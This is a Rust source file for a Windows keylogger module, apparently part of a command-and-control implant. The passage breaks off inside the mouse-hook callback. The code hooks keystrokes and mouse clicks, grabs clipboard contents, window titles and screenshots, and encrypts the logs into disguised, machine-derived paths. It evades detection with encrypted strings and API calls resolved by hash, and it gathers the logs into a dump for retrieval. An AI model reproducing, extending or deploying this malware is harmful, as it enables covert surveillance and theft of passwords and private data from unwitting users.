// ./src/agent/keylogger.rs

use crate::strcrypt_rt;
use strcrypt::aes_str;
use std::sync::{Arc, Mutex, OnceLock};
use std::io::{Read, Write};
use std::fs::{self, OpenOptions};
use std::path::Path;
use std::thread;
use std::time::Duration;

#[cfg(target_os = "windows")]
use std::sync::atomic::{AtomicU64, Ordering};
#[cfg(target_os = "windows")]
use std::time::{SystemTime, UNIX_EPOCH};

// Crypto & Utils
use aes_gcm::aead::{Aead, KeyInit};
use aes_gcm::{Aes256Gcm, Nonce};
use rand::{rngs::OsRng, RngCore};
use sha2::{Sha256, Digest};
use chrono::Utc;
use crate::utils;

#[cfg(target_os = "windows")]
use serde_json::json;

// --- CONFIGURATION ---
// Keylogger storage policy. The typed config tree has no keylogger section;
// these stay as local constants (gap reported for config-core).
static STORAGE_DIR: OnceLock<String> = OnceLock::new();
static CURRENT_LOG_FILE: OnceLock<String> = OnceLock::new();

// Keylogger storage paths, decrypted once and cached (were plain consts).
// Windows stores under %LOCALAPPDATA% (fallback %TEMP%) in a machine-derived
// subdir + filename: stable per agent install but not a fixed name, and off
// the CWD (the relative ./data dir landed on the user's Desktop when the
// agent was launched from there). Linux/macOS keep the legacy ./data layout.
fn storage_dir() -> &'static str {
    STORAGE_DIR.get_or_init(|| {
        #[cfg(target_os = "windows")]
        { compute_storage_dir() }
        #[cfg(not(target_os = "windows"))]
        { aes_str!("./data") }
    })
}
fn current_log_file() -> &'static str {
    CURRENT_LOG_FILE.get_or_init(|| {
        #[cfg(target_os = "windows")]
        { format!("{}.bin", derive_name("log")) }
        #[cfg(not(target_os = "windows"))]
        { aes_str!("current.bin") }
    })
}

/// Pick the storage base from environment values: LOCALAPPDATA preferred,
/// TEMP as fallback, None when neither is usable. Pure fn for unit tests.
pub fn storage_base_from_env(localappdata: Option<String>, temp: Option<String>) -> Option<String> {
    localappdata.or(temp).filter(|s| !s.is_empty())
}

/// Machine-derived, random-looking name component (12 lowercase hex chars):
/// stable per install, uncorrelatable across machines, per-purpose salted.
/// Consumed by the Windows path policy and the unit tests.
#[cfg_attr(not(any(target_os = "windows", test)), allow(dead_code))]
fn derive_name(purpose: &str) -> String {
    let machine_id = utils::get_persistent_id();
    let mut hasher = Sha256::new();
    hasher.update(machine_id.as_bytes());
    hasher.update(aes_str!("secure_c2_keylogger_path_salt_v1").as_bytes());
    hasher.update(purpose.as_bytes());
    let result = hasher.finalize();
    result[..6].iter().map(|b| format!("{:02x}", b)).collect()
}

#[cfg(target_os = "windows")]
fn compute_storage_dir() -> String {
    match storage_base_from_env(std::env::var("LOCALAPPDATA").ok(), std::env::var("TEMP").ok()) {
        Some(base) => format!("{}\\{}", base, derive_name("dir")),
        None => aes_str!("./data"),
    }
}
fn max_file_size() -> u64 { crate::config::config().agent.keylogger_max_bytes }
fn max_file_age_secs() -> u64 { crate::config::config().agent.keylogger_max_age_secs }

// --- GLOBAL BUFFER (sound, no unsafe) ---
static KEYLOG_BUFFER: OnceLock<Arc<Mutex<String>>> = OnceLock::new();

/// Get a reference to the global buffer, if initialized.
pub fn get_buffer() -> Option<&'static Arc<Mutex<String>>> {
    KEYLOG_BUFFER.get()
}

#[cfg(target_os = "windows")]
static LAST_ACTIVITY_SECS: AtomicU64 = AtomicU64::new(0);

// Dynamic Key Generation
fn get_local_storage_key() -> [u8; 32] {
    let machine_id = utils::get_persistent_id();
    let mut hasher = Sha256::new();
    hasher.update(machine_id.as_bytes());
    hasher.update(aes_str!("secure_c2_local_storage_salt_v1").as_bytes());
    let result = hasher.finalize();

    let mut key = [0u8; 32];
    key.copy_from_slice(&result);
    key
}

#[cfg(target_os = "windows")]
fn update_activity() {
    if let Ok(n) = SystemTime::now().duration_since(UNIX_EPOCH) {
        LAST_ACTIVITY_SECS.store(n.as_secs(), Ordering::Relaxed);
    }
}

// 1. Initialize Buffer & Background Flush Thread
pub fn init_buffer() -> Arc<Mutex<String>> {
    let buffer = KEYLOG_BUFFER.get_or_init(|| Arc::new(Mutex::new(String::new()))).clone();

    let buf_clone = buffer.clone();
    thread::spawn(move || {
        // Ensure storage directory exists
        let _ = fs::create_dir_all(storage_dir());

        loop {
            thread::sleep(Duration::from_secs(5));

            // 1. Check Rotation Policy (Size or Time)
            if let Err(e) = check_and_rotate_log() {
                if crate::agent::config::load().debug {
                    crate::debug_eprintln!("{}: {}", aes_str!("[-] Rotation Error"), e);
                }
            }

            // 2. Flush RAM to Disk
            let mut data_chunk = String::new();
            {
                if let Ok(mut guard) = buf_clone.lock() {
                    if !guard.is_empty() {
                        data_chunk = guard.clone();
                        guard.clear();
                    }
                }
            }

            if !data_chunk.is_empty() {
                if let Err(e) = secure_append(&data_chunk) {
                    if crate::agent::config::load().debug {
                        crate::debug_eprintln!("{}: {}", aes_str!("[-] Log Flush Error"), e);
                    }
                }
            }
        }
    });

    buffer
}

// Rotates current.bin -> archive_<ts>.bin if limits exceeded
fn check_and_rotate_log() -> std::io::Result<()> {
    let current_path = Path::new(storage_dir()).join(current_log_file());
    if !current_path.exists() { return Ok(()); }

    let metadata = fs::metadata(&current_path)?;

    // Check Size
    let size_exceeded = metadata.len() >= max_file_size();

    // Check Age
    let age_exceeded = if let Ok(created) = metadata.created() {
        if let Ok(elapsed) = created.elapsed() {
            elapsed.as_secs() >= max_file_age_secs()
        } else { false }
    } else { false };

    if size_exceeded || age_exceeded {
        let timestamp = Utc::now().format("%Y%m%d_%H%M%S").to_string();
        let archive_name = format!("{}{}{}", aes_str!("archive_"), timestamp, aes_str!(".bin"));
        let archive_path = Path::new(storage_dir()).join(archive_name);

        fs::rename(current_path, archive_path)?;
    }

    Ok(())
}

fn secure_append(text: &str) -> Result<(), Box<dyn std::error::Error>> {
    let path = Path::new(storage_dir()).join(current_log_file());

    let key = get_local_storage_key();
    let cipher = Aes256Gcm::new(&key.into());

    let mut nonce_bytes = [0u8; 12];
    OsRng.fill_bytes(&mut nonce_bytes);
    let nonce = Nonce::from_slice(&nonce_bytes);

    let ciphertext = cipher.encrypt(nonce, text.as_bytes())
        .map_err(|e| format!("{}: {}", aes_str!("Encrypt failed"), e))?;

    let mut file = OpenOptions::new().create(true).append(true).open(path)?;

    // Header: [Length u32 LE][Nonce 12][Ciphertext]
    let len = (ciphertext.len() as u32).to_le_bytes();
    file.write_all(&len)?;
    file.write_all(&nonce_bytes)?;
    file.write_all(&ciphertext)?;

    Ok(())
}

// 3. Retrieve All Logs (Iterate Archives + Current, Decrypt, Combine, Delete)
pub fn get_logs() -> String {
    let dir = Path::new(storage_dir());
    if !dir.exists() { return String::new(); }

    let mut files_to_process = Vec::new();

    // 1. Identify all bin files
    if let Ok(entries) = fs::read_dir(dir) {
        for entry in entries.flatten() {
            let path = entry.path();
            if let Some(ext) = path.extension() {
                if ext == aes_str!("bin").as_str() {
                    files_to_process.push(path);
                }
            }
        }
    }

    if files_to_process.is_empty() { return String::new(); }

    // 2. Sort by name (archive_ comes before current)
    files_to_process.sort();

    let key = get_local_storage_key();
    let cipher = Aes256Gcm::new(&key.into());
    let mut combined_data = format!("{}\n", strcrypt::aes_str!("KEYLOG_DUMP:"));

    // A file is deleted ONLY after every record decrypted cleanly - a
    // single corrupt record used to silently discard the whole archive.
    let mut clean_files: Vec<std::path::PathBuf> = Vec::new();

    for path in &files_to_process {
        let mut file_ok = true;
        if let Ok(mut file) = fs::File::open(path) {
            let mut buffer = Vec::new();
            if file.read_to_end(&mut buffer).is_ok() {
                // Decrypt Loop for this file
                let mut cursor = 0;
                while cursor < buffer.len() {
                    if cursor + 4 > buffer.len() { file_ok = false; break; }
                    let len_bytes: [u8; 4] = match buffer[cursor..cursor+4].try_into() {
                        Ok(b) => b,
                        Err(_) => { file_ok = false; break; }
                    };
                    let len = u32::from_le_bytes(len_bytes) as usize;
                    cursor += 4;

                    if cursor + 12 > buffer.len() { file_ok = false; break; }
                    let nonce_bytes = &buffer[cursor..cursor+12];
                    let nonce = Nonce::from_slice(nonce_bytes);
                    cursor += 12;

                    if cursor + len > buffer.len() { file_ok = false; break; }
                    let ciphertext = &buffer[cursor..cursor+len];
                    cursor += len;

                    match cipher.decrypt(nonce, ciphertext) {
                        Ok(pt) => match String::from_utf8(pt) {
                            Ok(s) => combined_data.push_str(&s),
                            Err(_) => file_ok = false,
                        },
                        Err(_) => file_ok = false,
                    }
                }
            } else {
                file_ok = false;
            }
        } else {
            file_ok = false;
        }
        if file_ok {
            clean_files.push(path.clone());
        }
    }

    // 3. Wipe only fully-decrypted files; corrupt ones stay for forensics.
    for path in clean_files {
        let _ = fs::remove_file(path);
    }

    combined_data
}


// --- WINDOWS IMPLEMENTATION ---

#[cfg(target_os = "windows")]
mod windows {
    use super::{aes_str, strcrypt_rt};
    use std::ptr;
    use std::sync::atomic::{AtomicBool, AtomicPtr, Ordering};
    use std::sync::Mutex;
    use std::thread;
    use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
    use std::ffi::c_void;
    use std::mem;
    use std::io::Cursor;

    use image::{RgbaImage, ImageOutputFormat};
    use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};
    use screenshots::Screen;
    use serde_json::json;
    use chrono::Utc;

    use super::{update_activity, LAST_ACTIVITY_SECS};

    // State Tracking - safe wrappers replacing static mut
    static LAST_WINDOW: Mutex<Option<String>> = Mutex::new(None);
    static LAST_CLIPBOARD: Mutex<Option<String>> = Mutex::new(None);

    // FFI Types
    type HHOOK = *mut c_void;
    type HINSTANCE = *mut c_void;
    type LRESULT = isize;
    type WPARAM = usize;
    type LPARAM = isize;
    type HANDLE = *mut c_void;

    // Win32 hook/message constants - OS-fixed (winuser.h), not mirrored by
    // the typed FFI config, so they stay const.
    const WH_KEYBOARD_LL: i32 = 13;
    const WH_MOUSE_LL: i32 = 14;
    const PM_REMOVE: u32 = 0x0001;
    const WM_KEYDOWN: usize = 0x0100;
    const WM_SYSKEYDOWN: usize = 0x0104;
    const WM_LBUTTONDOWN: usize = 0x0201;
    const WM_RBUTTONDOWN: usize = 0x0204;
    const WM_MOUSEWHEEL: usize = 0x020A;
    const SRCCOPY: u32 = 0x00CC0020;
    const DIB_RGB_COLORS: u32 = 0;
    const BI_RGB: u32 = 0;
    const CF_UNICODETEXT: u32 = 13;

    #[repr(C)]
    #[derive(Copy, Clone)]
    struct KBDLLHOOKSTRUCT {
        vk_code: u32, scan_code: u32, flags: u32, time: u32, dw_extra_info: usize,
    }

    #[repr(C)]
    #[derive(Copy, Clone)]
    struct MSLLHOOKSTRUCT {
        pt_x: i32, pt_y: i32, mouse_data: u32, flags: u32, time: u32, dw_extra_info: usize,
    }

    #[repr(C)]
    #[allow(non_snake_case)]
    struct BITMAPINFOHEADER {
        biSize: u32, biWidth: i32, biHeight: i32, biPlanes: u16, biBitCount: u16,
        biCompression: u32, biSizeImage: u32, biXPelsPerMeter: i32, biYPelsPerMeter: i32,
        biClrUsed: u32, biClrImportant: u32,
    }

    #[repr(C)]
    #[allow(non_snake_case)]
    struct BITMAPINFO {
        bmiHeader: BITMAPINFOHEADER,
        bmiColors: [u32; 1],
    }

    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn SetWindowsHookExA(id: i32, lpfn: unsafe extern "system" fn(i32, WPARAM, LPARAM) -> LRESULT, hmod: HINSTANCE, dwThreadId: u32) -> HHOOK {
        type F = unsafe extern "system" fn(i32, unsafe extern "system" fn(i32, WPARAM, LPARAM) -> LRESULT, HINSTANCE, u32) -> HHOOK;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SetWindowsHookExA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(id, lpfn, hmod, dwThreadId) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn UnhookWindowsHookEx(hhk: HHOOK) -> i32 {
        type F = unsafe extern "system" fn(HHOOK) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"UnhookWindowsHookEx")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hhk) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn CallNextHookEx(hhk: HHOOK, nCode: i32, wParam: WPARAM, lParam: LPARAM) -> LRESULT {
        type F = unsafe extern "system" fn(HHOOK, i32, WPARAM, LPARAM) -> LRESULT;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CallNextHookEx")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hhk, nCode, wParam, lParam) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn PeekMessageA(lpMsg: *mut c_void, hWnd: *mut c_void, min: u32, max: u32, rem: u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void, u32, u32, u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"PeekMessageA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(lpMsg, hWnd, min, max, rem) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn TranslateMessage(lpMsg: *const c_void) -> i32 {
        type F = unsafe extern "system" fn(*const c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"TranslateMessage")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(lpMsg) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn DispatchMessageA(lpMsg: *const c_void) -> isize {
        type F = unsafe extern "system" fn(*const c_void) -> isize;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"DispatchMessageA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(lpMsg) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn GetForegroundWindow() -> *mut c_void {
        type F = unsafe extern "system" fn() -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetForegroundWindow")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn GetWindowTextA(hWnd: *mut c_void, lpString: *mut u8, nMaxCount: i32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *mut u8, i32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetWindowTextA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hWnd, lpString, nMaxCount) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn MapVirtualKeyA(uCode: u32, uMapType: u32) -> u32 {
        type F = unsafe extern "system" fn(u32, u32) -> u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"MapVirtualKeyA")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(uCode, uMapType) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn GetKeyState(nVirtKey: i32) -> i16 {
        type F = unsafe extern "system" fn(i32) -> i16;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetKeyState")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(nVirtKey) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn GetDC(hWnd: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetDC")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hWnd) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn ReleaseDC(hWnd: *mut c_void, hDC: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ReleaseDC")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hWnd, hDC) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn OpenClipboard(hWndNewOwner: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"OpenClipboard")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hWndNewOwner) }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn CloseClipboard() -> i32 {
        type F = unsafe extern "system" fn() -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CloseClipboard")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f() }
    }
    /// Lazily resolved from user32.dll by name hash (import-table hygiene).
    unsafe fn GetClipboardData(uFormat: u32) -> HANDLE {
        type F = unsafe extern "system" fn(u32) -> HANDLE;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetClipboardData")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(uFormat) }
    }

    /// Lazily resolved from gdi32.dll by name hash (import-table hygiene).
    unsafe fn CreateCompatibleDC(hdc: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"gdi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateCompatibleDC")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hdc) }
    }
    /// Lazily resolved from gdi32.dll by name hash (import-table hygiene).
    unsafe fn CreateCompatibleBitmap(hdc: *mut c_void, nWidth: i32, nHeight: i32) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, i32, i32) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"gdi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateCompatibleBitmap")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hdc, nWidth, nHeight) }
    }
    /// Lazily resolved from gdi32.dll by name hash (import-table hygiene).
    unsafe fn SelectObject(hdc: *mut c_void, hgdiobj: *mut c_void) -> *mut c_void {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"gdi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SelectObject")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hdc, hgdiobj) }
    }
    /// Lazily resolved from gdi32.dll by name hash (import-table hygiene).
    unsafe fn BitBlt(hdcDest: *mut c_void, nXDest: i32, nYDest: i32, nWidth: i32, nHeight: i32, hdcSrc: *mut c_void, nXSrc: i32, nYSrc: i32, dwRop: u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, i32, i32, i32, i32, *mut c_void, i32, i32, u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"gdi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"BitBlt")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hdcDest, nXDest, nYDest, nWidth, nHeight, hdcSrc, nXSrc, nYSrc, dwRop) }
    }
    /// Lazily resolved from gdi32.dll by name hash (import-table hygiene).
    unsafe fn DeleteObject(ho: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"gdi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"DeleteObject")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(ho) }
    }
    /// Lazily resolved from gdi32.dll by name hash (import-table hygiene).
    unsafe fn DeleteDC(hdc: *mut c_void) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"gdi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"DeleteDC")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hdc) }
    }
    /// Lazily resolved from gdi32.dll by name hash (import-table hygiene).
    unsafe fn GetDIBits(hdc: *mut c_void, hbmp: *mut c_void, uStartScan: u32, cScanLines: u32, lpvBits: *mut c_void, lpbi: *mut BITMAPINFO, uUsage: u32) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *mut c_void, u32, u32, *mut c_void, *mut BITMAPINFO, u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"gdi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetDIBits")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hdc, hbmp, uStartScan, cScanLines, lpvBits, lpbi, uUsage) }
    }

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GlobalLock(hMem: HANDLE) -> *mut c_void {
        type F = unsafe extern "system" fn(HANDLE) -> *mut c_void;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GlobalLock")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hMem) }
    }
    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn GlobalUnlock(hMem: HANDLE) -> i32 {
        type F = unsafe extern "system" fn(HANDLE) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GlobalUnlock")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(hMem) }
    }

    static KB_HOOK: AtomicPtr<c_void> = AtomicPtr::new(ptr::null_mut());
    static MS_HOOK: AtomicPtr<c_void> = AtomicPtr::new(ptr::null_mut());
    static RUNNING: AtomicBool = AtomicBool::new(false);

    unsafe extern "system" fn kb_hook_callback(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
        if n_code >= 0 && (w_param == WM_KEYDOWN || w_param == WM_SYSKEYDOWN) {
            update_activity();
            let kbd = *(l_param as *const KBDLLHOOKSTRUCT);
            process_key(&kbd);
        }
        CallNextHookEx(KB_HOOK.load(Ordering::Relaxed), n_code, w_param, l_param)
    }

    // Capture_context is no longer called directly inside the hook callback.
    // Low-level mouse hooks must return quickly - GDI allocation + PNG encoding can
    // exceed the LowLevelHooksTimeout (default 5 s), causing Windows to silently
    // remove the hook. The click coordinates are copied by value into the closure
    // so the spawned thread owns them independently of the hook struct lifetime.
    unsafe extern "system" fn ms_hook_callback(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
        if n_code >= 0 {
            update_activity();
            let ms = *(l_param as *const MSLLHOOKSTRUCT);
            let x = ms.pt_x;
            let y = ms.pt_y;

            match w_param {
                WM_LBUTTONDOWN => {
                    log_json(aes_str!("mouse").as_str(), json!({ aes_str!("action").as_str(): aes_str!("click_left"), "x": x, "y": y }));
                    // Offload to a worker thread so the callback returns immediately.
                    thread::spawn(move || capture_context(x, y));
                },
                WM_RBUTTONDOWN => {
                    log_json(aes_str!("mouse").as_str(), json!({ aes_str!("action").as_str(): aes_str!("click_right"), "x": x, "y": y }));
                },
                WM_MOUSEWHEEL => {
                    let delta = (ms.mouse_data >> 16) as i16;
                    let dir = if delta > 0 { aes_str!("up") } else { aes_str!("down") };
                    log_json(aes_str!("mouse").as_str(), json!({ aes_str!("action").as_str(): aes_str!("scroll"), "dir": dir, "x": x, "y": y }));
                },
                _ => {}
            }
        }
        CallNextHookEx(MS_HOOK.load(Ordering::Relaxed), n_code, w_param, l_param)
